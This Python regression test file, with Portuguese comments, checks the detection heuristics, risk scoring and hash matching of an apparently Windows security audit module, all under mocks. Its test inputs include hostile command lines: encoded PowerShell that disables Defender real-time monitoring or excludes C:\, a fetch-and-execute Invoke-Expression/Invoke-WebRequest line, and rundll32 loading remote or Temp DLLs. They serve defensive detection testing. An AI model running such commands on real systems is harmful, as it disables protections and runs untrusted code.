"""Regressões de precisão: nenhuma amostra é executada e não há mutações reais."""
import base64
from unittest.mock import patch
import protecao as p

PS = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
SEARCH = r"C:\Windows\System32\SearchProtocolHost.exe"
RUNDLL = r"C:\Windows\System32\rundll32.exe"

def enc(texto):
    return "-NoProfile -NonInteractive -EncodedCommand "+base64.b64encode(texto.encode("utf-16-le")).decode()

def tarefa(exe,args,pasta="\\Microsoft\\Windows\\ApplicationData\\"):
    return {"nome":"CleanupTemporaryState","pasta":pasta,"estado":"Ready","acoes":[
        {"exe":exe,"args":args,"cwd":"","classe":"MSFT_TaskExecAction"}]}

def testar():
    # Não é allowlist: nome do Windows nunca neutraliza um caminho/argumento suspeito.
    for exe,args in [
        (SEARCH,r"C:\Users\Ana\AppData\Local\Temp\WindowsSearch"),
        (PS,enc("Get-Date")),
        (PS,enc("Get-Date").replace("-NonInteractive ","")),
        (PS,enc("Get-MpPreference")),
        (RUNDLL,r"Windows.Storage.ApplicationData.dll,CleanupTemporaryState %LOCALAPPDATA%\Temp"),
        (r"C:\Program Files\Tool\app.exe",r"--cache C:\Temp\debug_tool"),
    ]:
        sinais=p._suspeita(exe,args)
        assert sinais and p._risco(sinais)=="Revisão",(exe,args,sinais)
    assert not p._suspeita(r"C:\Program Files\debug_toolkit\normal.exe","")
    assert not p._suspeita(SEARCH,"")
    for exe,args in [
        (r"C:\Users\Ana\AppData\Local\Temp\SearchProtocolHost.exe",""),
        (r"C:\ProgramData\GuardJava_net5\PiloMeta.exe",""),
        (r"C:\ProgramData\MSVS_x86\x.exe",""),
        (PS,enc("Set-MpPreference -DisableRealtimeMonitoring $true")),
        (PS,enc("Add-MpPreference -ExclusionPath 'C:\\'")),
        (PS,"-EncodedCommand !"),
        (PS,"-EncodedCommand"),
        (PS,enc("Get-Date")+"!"),
        ("cmd.exe","/c powershell.exe "+enc("Set-MpPreference -DisableRealtimeMonitoring $true")),
        (PS,"-EncodedCommand "+"A"*65540),
        (PS,r"-WindowStyle Hidden -Command C:\Users\Ana\AppData\Local\Temp\a.ps1"),
        (PS,"-Command 'Invoke-Expression (Invoke-WebRequest https://example.invalid)'"),
        (RUNDLL,r"C:\Users\Ana\AppData\Local\Temp\a.dll,Entry"),
        (RUNDLL,"https://example.invalid/a.dll"),
    ]:
        sinais=p._suspeita(exe,args)
        assert sinais and p._risco(sinais)=="Atenção",(exe,sinais)
    # Mesmo pasta Microsoft não oculta ameaça, e não autoriza mutação automática.
    a,_=p._tarefa_achado(tarefa(RUNDLL,r"%LOCALAPPDATA%\Temp"))
    assert a.risco=="Revisão" and not a.acao
    a,_=p._tarefa_achado(tarefa(PS,enc("Set-MpPreference -DisableRealtimeMonitoring $true")))
    assert a.risco=="Atenção" and not a.acao
    a,_=p._tarefa_achado(tarefa(RUNDLL,r"%LOCALAPPDATA%\Temp","\\"))
    assert a.risco=="Revisão" and not a.acao
    with patch.object(p,"_json") as json_call:
        try:p.corrigir_tarefa(a)
        except ValueError:pass
        else:raise AssertionError("Correção de indício fraco permitida")
        json_call.assert_not_called()
    a,_=p._tarefa_achado(tarefa(r"C:\Temp\teste.exe","","\\"))
    assert a.risco=="Atenção" and a.acao=="tarefa"
    # O coletor exclui somente o próprio processo por PID (não todo PowerShell).
    assert "Where-Object {$_.ProcessId -ne $PID}" in p.PERSISTENCIA_PS
    r={"status":{"AntivirusEnabled":False},"pref":{"path":["D:\\"],"process":[],"ext":[]},"erros":[]}
    assert all(x.risco=="Alto" for x in p.achados_estado(r))
    proc={"Name":"powershell.exe","ExecutablePath":PS,"CommandLine":enc("Get-Date"),
          "ProcessId":123,"Criacao":"2026-01-01T12:00:00.0000000Z"}
    dados={"tarefas":[tarefa(RUNDLL,r"%LOCALAPPDATA%\Temp")],
           "processos":[proc,dict(proc,ProcessId=124,CommandLine=enc("Set-MpPreference -DisableRealtimeMonitoring $true"))],
           "wmi":[{"Name":"Revisão WMI","CommandLineTemplate":"exemplo"}],
           "ameacas":[{"IsActive":True,"ThreatID":123,"ThreatName":"Amostra simulada"}],"erros":[]}
    confirmado=p.Achado("arquivo",r"C:\ProgramData\x.dll","Confirmado","Hash conhecido","Amostra simulada")
    with patch.object(p,"estado",return_value=r),patch.object(p,"persistencia",return_value=dados),patch.object(p,"_filhos",return_value=[]),patch.object(p,"_auditar_hashes",return_value=([confirmado],1,True)) as hashes:
        achados,erros,n,_=p.auditar()
        assert n==1 and erros and confirmado in achados
        assert any(x.tipo=="ameaca" and x.risco=="Alto" for x in achados)
        assert any(x.tipo=="wmi" and x.risco=="Atenção" for x in achados)
        processos=[x for x in achados if x.tipo=="processos"]
        assert len(processos)==2 and {x.risco for x in processos}=={"Revisão","Atenção"}
        assert len({x.chave for x in processos})==2
        assert PS in hashes.call_args.args[0]
        assert any(x.tipo=="tarefa" and x.risco=="Revisão" for x in achados)
        with patch.object(p,"_json",return_value={"ativo":True}) as revalidar:
            assert "ainda presente" in p.verificar(processos[0])
            assert "CreationDate" in revalidar.call_args.args[0] and "ProcessId" in revalidar.call_args.args[0]
    from types import SimpleNamespace
    sha=next(iter(p.IOC))
    with patch.object(p,"_regular",return_value=SimpleNamespace(st_size=1)),patch.object(p,"_hash",return_value=sha),patch.object(p,"_subpasta",return_value=True):
        found,n,partial=p._auditar_hashes([r"C:\ProgramData\amostra.dll"])
        assert n==1 and not partial and found[0].risco=="Confirmado" and found[0].acao=="arquivo"
    # Validação em camadas, sem executar binários ou depender do Defender real.
    pai=r"C:\Windows\System32\SearchIndexer.exe"
    parent={"Name":"SearchIndexer.exe","ExecutablePath":pai,"CommandLine":f'"{pai}" /Embedding',
            "ProcessId":100,"ParentProcessId":4,"Criacao":"2026-01-01T12:00:00.0000000Z"}
    cmd=(f'"{SEARCH}" '+r'Global\UsGthrFltPipeMssGthrPipe14_ Global\UsGthrCtrlFltPipeMssGthrPipe14 1 -2147483646 '
         +r'"Software\Microsoft\Windows Search" "Mozilla/4.0 (compatible; MSIE 6.0; Windows NT; MS Search 4.0 Robot)" '
         +r'"C:\ProgramData\Microsoft\Search\Data\Temp\usgthrsvc" "DownLevelDaemon"')
    child={"Name":"SearchProtocolHost.exe","ExecutablePath":SEARCH,"CommandLine":cmd,
           "ProcessId":101,"ParentProcessId":100,"Criacao":"2026-01-01T12:01:00.0000000Z"}
    ident=SimpleNamespace(st_dev=1,st_ino=2,st_size=100,st_mtime_ns=3,st_ctime_ns=4)
    subject="CN=Microsoft Windows, O=Microsoft Corporation, L=Redmond, S=Washington, C=US"
    valid={"assinaturas":[{"caminho":x,"status":"Valid","subject":subject} for x in (SEARCH,pai)],
           "processos":[parent,child]}
    dados={"tarefas":[],"servicos":[],"inicio":[],"wmi":[],"processos":[parent,child],"ameacas":[],"eventos":[],"erros":[]}
    import os
    with patch.dict(os.environ,{"SystemRoot":r"C:\Windows","ProgramData":r"C:\ProgramData"}),patch.object(p,"estado",return_value=r),patch.object(p,"persistencia",return_value=dados),patch.object(p,"_filhos",return_value=[]),patch.object(p,"_regular",return_value=ident),patch.object(p,"_hash",return_value="a"*64),patch.object(p,"_assinaturas_search",return_value=valid) as assinatura:
        assert p._contexto_search(child,{100:parent})
        assert p._contexto_search(dict(child,CommandLine=cmd+' "1"'),{100:parent})
        resultado=p.auditar()
        assert len(resultado)==4 and resultado.revisoes_descartadas
        assert not any(x.tipo=="processos" for x in resultado[0])
        assert any(x.tipo=="exclusao" for x in resultado[0])
        assinatura.assert_called_once()
        for novo in (dict(child,CommandLine=cmd+r' C:\Temp\estranho.dll'),
                     dict(child,CommandLine=cmd.replace("Pipe14 ","Pipe15 ")),
                     dict(child,ExecutablePath=r"C:\Temp\SearchProtocolHost.exe"),
                     dict(child,ParentProcessId=999),dict(child,Criacao=parent["Criacao"])):
            assert p._contexto_search(novo,{100:parent}) is None
        for resposta in (dict(valid,assinaturas=[dict(valid["assinaturas"][0],status="NotSigned"),valid["assinaturas"][1]]),
                         dict(valid,assinaturas=[dict(valid["assinaturas"][0],subject="CN=Outro"),valid["assinaturas"][1]]),
                         dict(valid,processos=[parent,dict(child,Criacao="2026-01-02T12:01:00Z")])):
            assinatura.return_value=resposta
            assert any(x.tipo=="processos" for x in p.auditar()[0])
        assinatura.side_effect=TimeoutError()
        assert any(x.tipo=="processos" for x in p.auditar()[0])
        assinatura.side_effect=None;assinatura.return_value=valid
        for ameacas in (None,[{"IsActive":True,"ThreatID":1}]):
            assinatura.reset_mock();dados["ameacas"]=ameacas
            assert any(x.tipo=="processos" for x in p.auditar()[0])
            assinatura.assert_not_called()
        dados["ameacas"]=[]
        with patch.object(p,"_hash",return_value=sha):
            resultado=p.auditar()
            assert any(x.risco=="Confirmado" for x in resultado[0])
            assert any(x.tipo=="processos" for x in resultado[0])
        with patch.object(p,"_hash",return_value=None):
            assert any(x.tipo=="processos" for x in p.auditar()[0])
    # Pendências são cobertura, não risco e não mudam a prioridade.
    caminhos=[fr"C:\ProgramData\{i}.exe" for i in range(7)]
    tamanhos={caminhos[0]:1,caminhos[1]:p.MAX_ARQUIVO+1,caminhos[2]:2,
              caminhos[3]:3,caminhos[4]:4,caminhos[5]:1,caminhos[6]:1}
    def regular(c,info=None):
        if c==caminhos[2]:
            if info is not None:info["motivo"]="Acesso negado"
            return None
        return SimpleNamespace(st_size=tamanhos[c])
    def ler(c,info=None,**kwargs):
        if c==caminhos[3]:
            info["motivo"]="Arquivo bloqueado por outra operação";return None
        return sha if c==caminhos[0] else "b"*64
    with patch.object(p,"_regular",side_effect=regular) as stat_call,patch.object(p,"_hash",side_effect=ler) as hash_call,patch.object(p,"MAX_ARQUIVOS",2):
        resultado=p._auditar_hashes(caminhos+[caminhos[0]])
        achados,n,parcial=resultado
        assert n==2 and parcial and resultado.verificados==1
        assert len(achados)==1 and achados[0].risco=="Confirmado"
        assert len(resultado.pendencias)==6
        motivos=[x.motivo for x in resultado.pendencias]
        assert "32 MiB" in motivos[0] and motivos[1]=="Acesso negado" and "bloqueado" in motivos[2]
        assert all("quantidade" in m for m in motivos[3:])
        assert stat_call.call_count==4 and hash_call.call_count==2
    with patch.object(p,"_regular",side_effect=regular),patch.object(p,"_hash",side_effect=ler),patch.object(p,"MAX_BYTES",1),patch.object(p,"MAX_PENDENCIAS",2):
        resultado=p._auditar_hashes(caminhos)
        assert resultado.verificados==1 and len(resultado.pendencias)==2 and resultado.omitidas==4
    with patch.object(p,"_local",return_value=True),patch.object(p.os,"stat",side_effect=FileNotFoundError()):
        info={};assert p._regular(caminhos[0],info) is None and info["motivo"]=="Arquivo não localizado"
    with patch.object(p,"_local",return_value=True),patch.object(p.os,"stat",side_effect=PermissionError()):
        info={};assert p._regular(caminhos[0],info) is None and info["motivo"]=="Acesso negado"
    # Alias do Windows não é aberto, não é classificado como seguro nem removido.
    alias=SimpleNamespace(st_size=0,st_file_attributes=0x400,st_reparse_tag=0x8000001B)
    with patch.object(p,"_local",return_value=True),patch.object(p.os,"stat",return_value=alias),patch("builtins.open") as abertura:
        resultado=p.verificar_pendencia(p.PendenciaArquivo(caminhos[0],"Link"))
        assert resultado.pendencia is not None and "Alias" in resultado.pendencia.motivo
        assert resultado.achado is None;abertura.assert_not_called()
    # Leitura real de dados inofensivos e limite individual; nenhum inventário ou Defender.
    import tempfile,hashlib
    from pathlib import Path
    with tempfile.TemporaryDirectory() as temp:
        arquivo=Path(temp).resolve()/"amostra.txt";arquivo.write_bytes(b"teste local")
        pend=p.PendenciaArquivo(str(arquivo),"Limite de quantidade atingido")
        with patch.object(p,"_local",return_value=True),patch.object(p,"persistencia") as inventario:
            resultado=p.verificar_pendencia(pend)
            assert resultado.pendencia is None and resultado.achado is None
            assert p._hash(str(arquivo))==hashlib.sha256(b"teste local").hexdigest()
            info={};assert p._hash(str(arquivo),info,teto=1) is None and "limite" in info["motivo"]
            with patch.dict(p.IOC,{hashlib.sha256(b"teste local").hexdigest():("Teste","Local")}):
                resultado=p.verificar_pendencia(pend)
                assert resultado.achado.risco=="Confirmado"
            arquivo.unlink()
            assert p.verificar_pendencia(pend).pendencia.motivo=="Arquivo não localizado"
            inventario.assert_not_called()
    def hash_manual(c,info,**kwargs):
        assert kwargs["teto"]==p.MAX_ARQUIVO_MANUAL
        info["tamanho"]=p.MAX_ARQUIVO+1
        return sha
    pend=p.PendenciaArquivo(caminhos[0],"Limite por arquivo")
    with patch.object(p,"_hash",side_effect=hash_manual) as leitura,patch.object(p,"persistencia") as inventario:
        resultado=p.verificar_pendencia(pend)
        assert resultado.pendencia is None and resultado.achado.risco=="Confirmado"
        assert not resultado.achado.acao
        leitura.assert_called_once();inventario.assert_not_called()
    # Arquivo maior que o limite de correção nunca ganha exclusão automática.
    with patch.object(p,"_subpasta",return_value=True):
        assert not p._achado_hash(caminhos[0],sha,p.MAX_ARQUIVO+1).acao
    # Apresentação não promove uma conexão ou uma escuta a ameaça.
    from apresentacao_rede import conexoes,perfis,regras,alteracoes
    rede={"perfis":[{"Name":"Private","Enabled":"True","DefaultInboundAction":"Block"}],
          "processos":[{"ProcessId":42,"Name":"chrome.exe","ExecutablePath":"C:/Chrome/chrome.exe"}],
          "tcp":[{"OwningProcess":42,"State":"Established","LocalAddress":"::1","LocalPort":50000,"RemoteAddress":"2001:db8::2","RemotePort":443},
                 {"OwningProcess":0,"State":"Listen","LocalPort":135,"RemotePort":0}],
          "udp":[{"OwningProcess":42,"LocalPort":5353}],"regras":[
              {"nome":"ampla","titulo":"Entrada","perfil":"Public","porta":["3389"],"protocolo":"TCP","programa":"Any","servico":"Any","remoto":["Any"]},
              {"nome":"restrita","titulo":"Entrada restrita","perfil":"Public","porta":["3389"],"remoto":["192.0.2.1"]}],"erros":[]}
    with patch.object(p,"rede") as consultar:
        linhas=conexoes(rede)
        assert linhas[0]["linha"]==("chrome.exe","TCP","50000","443","2001:db8::2","Conectado")
        assert "2001:db8::2" in linhas[0]["detalhe"]
        assert linhas[1]["linha"][3]==linhas[2]["linha"][3]=="—"
        assert "PID: 0" in linhas[1]["detalhe"]
        assert [x["estado"] for x in perfis(rede)]==["Não informado","Ativo","Não informado"]
        assert [x["linha"][-1] for x in regras(rede)]==["Atenção","—"]
        assert not conexoes({"tcp":None,"udp":[]})
        assert alteracoes(["2026-01-01\nHKLM\\Exclusions\\Paths"])[0]["linha"][1]=="Exclusões do Defender"
        consultar.assert_not_called()
    print("Proteção: sinais isolados, sinais fortes, identidade, correções e IOC aprovados.",flush=True)

if __name__=="__main__":
    testar()
